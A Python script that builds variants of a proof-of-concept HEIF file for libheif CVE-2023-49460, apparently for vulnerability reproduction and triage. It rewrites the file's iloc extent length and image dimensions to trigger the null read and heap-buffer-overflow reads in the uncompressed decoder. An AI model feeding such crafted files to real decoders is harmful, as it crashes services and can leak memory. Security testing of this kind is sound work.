#!/usr/bin/env python3
"""Generate HEIF probe files for libheif.cve-2023-49460.

Usage: python3 uncdata_build_cases.py POC OUTDIR

POC is the dataset PoC (/testcase/poc), an HEIF file whose single 'unci'
(uncompressed) item has an iloc box with zero extents, so the item data is
empty and UncompressedImageCodec::decode_uncompressed_image reads from the
null uncompressed_data.data() (the reported CVE, a SEGV on the null page).

Each generated case keeps every box of the PoC except:
- the iloc box (file offset 100, size 30) is rewritten with one extent of
  construction_method 0, offset_size 0 (extent offset 0, so the extent
  reads from the start of the file) and length_size 4 (a 4-byte extent
  length L), so the item data is file[0:L], a non-empty buffer of L bytes
  when L > 0;
- the ispe image_width (file offset 221..224) and image_height (225..228)
  when a case overrides the default 20x10.

The uncompressed codec reads width*height*bytes_per_pixel source bytes
(bytes_per_pixel is 3 for the PoC's three 8-bit components), so a buffer
smaller than that is read out of bounds. L == 0 reproduces the null read;
0 < L < width*height*3 is a heap-buffer-overflow read on the component
interleave branch; L >= width*height*3 holds the whole image and decodes.

OUTDIR/MANIFEST lists every case with its L, width, height and the derived
needed = width*height*3.
"""
import os
import struct
import sys
from pathlib import Path


def build_iloc(length, box_size=30):
    vf = b"\x00\x00\x00\x00"
    values4 = struct.pack(">H", (0 << 12) | (4 << 8) | (0 << 4))  # offset_size 0, length_size 4
    body = vf + values4 + struct.pack(">HHHHI", 1, 1, 0, 1, length)  # count, id, dri, extcount, length
    box = struct.pack(">I", box_size) + b"iloc" + body
    box += b"\x00" * (box_size - len(box))
    assert len(box) == box_size
    return box


def make(poc, length, width=None, height=None):
    v = bytearray(poc)
    v[100:130] = build_iloc(length)
    if width is not None:
        v[221:225] = struct.pack(">I", width)
    if height is not None:
        v[225:229] = struct.pack(">I", height)
    return v


# (name, length, width, height). width/height None keeps the PoC's 20x10.
CASES = [
    ("short_L1", 1, None, None),
    ("short_L16", 16, None, None),
    ("short_L64", 64, None, None),
    ("short_L100", 100, None, None),
    ("short_L419", 419, None, None),
    ("mid_L200", 200, None, None),
    ("mid_L500", 500, None, None),
    ("ample_L600", 600, None, None),
    ("ample_L1000", 1000, None, None),
    ("ample_L4000", 4000, None, None),
    ("dims20_L350", 350, 20, 10),
    ("dims10_L350", 350, 10, 10),
    ("dimsbig_L600", 600, 40, 20),
    ("dimsbig_L2400", 2400, 40, 20),
]


def main():
    poc = bytearray(Path(sys.argv[1]).read_bytes())
    out = Path(sys.argv[2])
    out.mkdir(parents=True, exist_ok=True)
    # the dataset PoC itself (empty extents), copied unchanged
    (out / "poc_dataset").write_bytes(poc)
    man = ["poc_dataset L=0 w=20 h=10 needed=600 (dataset PoC, zero extents)"]
    for name, length, w, h in CASES:
        width = w if w is not None else 20
        height = h if h is not None else 10
        needed = width * height * 3
        (out / name).write_bytes(make(poc, length, w, h))
        man.append(f"{name} L={length} w={width} h={height} needed={needed}")
    (out / "MANIFEST").write_text("\n".join(man) + "\n")
    print("\n".join(man))


if __name__ == "__main__":
    main()
